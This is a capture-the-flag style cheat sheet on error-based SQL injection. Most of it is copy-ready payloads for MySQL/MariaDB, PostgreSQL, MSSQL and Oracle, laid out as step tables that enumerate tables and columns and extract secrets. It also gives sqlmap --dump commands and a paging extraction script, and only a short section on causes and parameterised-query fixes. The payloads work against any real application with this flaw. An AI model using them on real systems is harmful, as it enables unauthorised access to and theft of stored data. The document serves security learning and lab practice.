# Error-based SQLi (the DB error text is shown to you)

**Signs**: `'` prints the database's own error on the page, e.g.
`Search failed: (1064, "You have an error in your SQL syntax…")`. Hint "the shelves talk when
ruffled", "make it stumble".

**Idea**: you can't see query results, but you *can* see errors. So make the database fail **in
a way that quotes your data back** inside the error message. You never need to count columns.

**Frame** (what wraps every payload — adapt the start to your context):

| Your input sits in… | Start with | End with |
|---|---|---|
| `WHERE name='<you>'` | `x' OR ` (or `<existing value>' AND `) | `-- -` |
| `WHERE name LIKE '%<you>%'` | `%' AND ` | `-- -` |
| `WHERE id=<you>` (number) | `1 AND ` | `-- -` |

⚠ **The row must exist for `AND`.** The DB only evaluates your function for rows that pass the
first condition. `x' AND updatexml(…)` with no product called `x` → **no error, normal empty
page**. So: in a LIKE search use `%'` (matches every row), otherwise a value that exists
(`mouse' AND …`), or switch to **`x' OR updatexml(…)-- -`**.

Below, `F(X)` = the error function wrapped around the value `X` you want to read.

---

## MySQL / MariaDB — `updatexml` / `extractvalue`

`updatexml(doc, xpath, new)` raises `XPATH syntax error: '<the xpath>'` when the XPath is invalid.
Starting it with `~` (`0x7e`) guarantees it's invalid, so the error echoes **your value**:

```
F(X) = updatexml(1, CONCAT(0x7e, (X)), 1)        -- or: extractvalue(1, CONCAT(0x7e, (X)))
```
⚠ The message shows only **~32 characters** of the value. Long values → step 5.

| Step | Send (in a LIKE search) | You see | Take → put into the next step |
|---|---|---|---|
| 1 | `%' AND updatexml(1,CONCAT(0x7e,database()),1)-- -` | `XPATH syntax error: '~appdb'` | DB name (`appdb`) — optional, `database()` works below anyway |
| 2 | `%' AND updatexml(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())),1)-- -` | `'~products,vault'` | the table that looks secret → **T** (`vault`) |
| 3 | `%' AND updatexml(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='T')),1)-- -` | `'~id,item,secret'` | the column → **C** (`secret`) |
| 4 | `%' AND updatexml(1,CONCAT(0x7e,(SELECT C FROM T LIMIT 1)),1)-- -` | `'~flag{2448948fc9a1ad3173dc9fd8b'` | cut off (no `}`) → step 5 |
| 5 | `%' AND updatexml(1,CONCAT(0x7e,SUBSTRING((SELECT C FROM T LIMIT 1),1,30)),1)-- -` then `…,31,30)…`, `…,61,30)…` | 30 chars per request | join the pieces until you see `}` |

If step 2's list is itself cut off: page it the same way (`SUBSTRING((SELECT GROUP_CONCAT…),31,30)`)
or ask one table at a time: `(SELECT table_name FROM information_schema.tables WHERE
table_schema=database() LIMIT 0,1)`, then `LIMIT 1,1`, `LIMIT 2,1`…

Several rows in T? `(SELECT C FROM T LIMIT 0,1)`, `LIMIT 1,1`, … or
`(SELECT GROUP_CONCAT(C) FROM T)` + paging.

**Errors you may get instead and what they mean**

| Error | Fix |
|---|---|
| `1064 … syntax … near '…'` | the text after `near` is the part that broke: unclosed `'`, a literal `...`, or the rest of the query not commented (`-- -` missing / no space after `--`) |
| `1242 Subquery returns more than 1 row` | add `LIMIT 0,1` or use `GROUP_CONCAT` |
| **no error at all**, just the normal (empty) page | your `AND` was never evaluated: no row matched before it → use `%' AND` / an existing value / `x' OR` (see ⚠ above) |
| `1054 Unknown column 'x'` | wrong column name: redo step 3 |
| `1146 Table 'appdb.x' doesn't exist` | wrong table name: redo step 2 |
| the page shows `~appdb` but the error is HTML-escaped (`&#39;`) | normal — read past the escaping |

**Plan B (MySQL 5.x, no XML functions)** — duplicate key error:
```sql
%' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((X),FLOOR(RAND(0)*2))k FROM information_schema.tables GROUP BY k)a)-- -
```
→ `Duplicate entry '<X>1' for key 'group_key'` (~64 chars).

---

## PostgreSQL — cast to int

```
F(X) = CAST((X) AS int)          -- payload:  x' OR 1=CAST((X) AS int)--
```
| Step | X | You see | Take |
|---|---|---|---|
| 1 | `current_database()` | `invalid input syntax for type integer: "appdb"` | DB name |
| 2 | `(SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public')` | `…: "products,vault"` | **T** |
| 3 | `(SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='T')` | `…: "id,secret"` | **C** |
| 4 | `(SELECT C FROM T LIMIT 1)` | `…: "flag{…}"` | whole value (no 32-char limit) |

## MSSQL — convert to int

```
F(X) = CONVERT(int,(X))          -- payload:  x' OR 1=CONVERT(int,(X))--
```
| Step | X | You see | Take |
|---|---|---|---|
| 1 | `DB_NAME()` | `Conversion failed when converting the nvarchar value 'appdb' to data type int.` | DB name |
| 2 | `(SELECT STRING_AGG(name,',') FROM sys.tables)` (old servers: `(SELECT TOP 1 name FROM sys.tables)` then `WHERE name NOT IN ('first')`) | `… value 'products,vault' …` | **T** |
| 3 | `(SELECT STRING_AGG(column_name,',') FROM information_schema.columns WHERE table_name='T')` | `… 'id,secret' …` | **C** |
| 4 | `(SELECT TOP 1 C FROM T)` | `… 'flag{…}' …` | the value |

## Oracle — `CTXSYS` / `XMLType`

```sql
x' OR 1=CTXSYS.DRITHSX.SN(1,(X))--          → ORA-20000: … <X> …
x' OR 1=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||(X)||CHR(62))) FROM dual)--   → ORA-31011 … <X>
```
Tables: `(SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY 1) FROM user_tables)`;
columns: `… FROM all_tab_columns WHERE table_name='T'` (Oracle names are UPPERCASE).

## SQLite
No function that echoes data in an error → use [UNION](union-based.md) or
[boolean blind](boolean-blind.md).

---

## With sqlmap (standard tool)
`--technique=E` = error-based only. sqlmap pages around the ~32-char `updatexml` limit by itself.
```bash
sqlmap -u "$T/search?q=a" -p q --technique=E --batch --dbs
sqlmap -u "$T/search?q=a" -p q --technique=E --batch -D appdb --tables
sqlmap -u "$T/search?q=a" -p q --technique=E --batch -D appdb -T vault --dump
```
- Not found? Help it with the frame from the table above: `--prefix "%' AND " --suffix "-- -"`,
  or raise `--level 3 --risk 2`. Logged in: `--cookie "session=<cookie>"`. POST: `--data "q=a"`.
- More: [tools/sqlmap.md](../tools/sqlmap.md).

## Script

Does steps 4–5 (paging) for you; use it for any `X`:
```bash
python scripts/sqli/error_extract.py "$T/search?q={}" --prefix "%' AND " \
  --query "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
python scripts/sqli/error_extract.py "$T/search?q={}" --prefix "%' AND " --query "SELECT secret FROM vault LIMIT 1"
python scripts/sqli/error_extract.py "$T/item?id={}" --prefix "x' OR " --suffix "--" --dbms postgres --query "SELECT secret FROM vault LIMIT 1"
```
POST forms: `--data 'q={}'`; JSON/GraphQL bodies: `--json '{"q":"{}"}'`.
The page HTML-escapes? The script unescapes before reading. Also:
`python scripts/lib/flaggrep.py <url>`.

Seen in: `sqli2` (TechBazaar, MariaDB, LIKE search, `updatexml` → `vault.secret`, flag in 2 pieces).

## Why it happens
Two mistakes together: the program builds the sql **text** by gluing user input into it, so the database parses
part of the input as sql code. the quote/number you send ends the "data" part early and the rest
is executed. **and** the app shows the database's error message to
the user. Functions like `updatexml` put their (invalid) argument in the error text, so the error
becomes a data channel.
```python
try:
    rows = db.execute(f"SELECT name FROM products WHERE name LIKE '%{q}%'").fetchall()
except Exception as e:
    return f"Search failed: {e}"           # CWE-209: the DB error (with your data) is shown
```

## Fix
```python
cur.execute(f"SELECT * FROM t WHERE x = '{v}'")          # vulnerable: v becomes code
cur.execute("SELECT * FROM t WHERE x = ?", (v,))         # fixed: v is always just a value
```
```php
$pdo->query("SELECT * FROM t WHERE x = '" . $_GET['v'] . "'");                 // vulnerable
$st = $pdo->prepare("SELECT * FROM t WHERE x = ?"); $st->execute([$_GET['v']]); // fixed
```
- Catch DB errors, log them server-side, show a generic message ("Search failed, try again").

**Explain it (exam)**: "Error-based SQL injection (CWE-89 + CWE-209): input concatenated into a LIKE
query and the raw MariaDB error echoed; `updatexml(1,CONCAT(0x7e,(subquery)),1)` raises an XPATH
error that contains the subquery result (~32 chars, read in pieces with SUBSTRING). Fix:
parameterised query + generic error page."
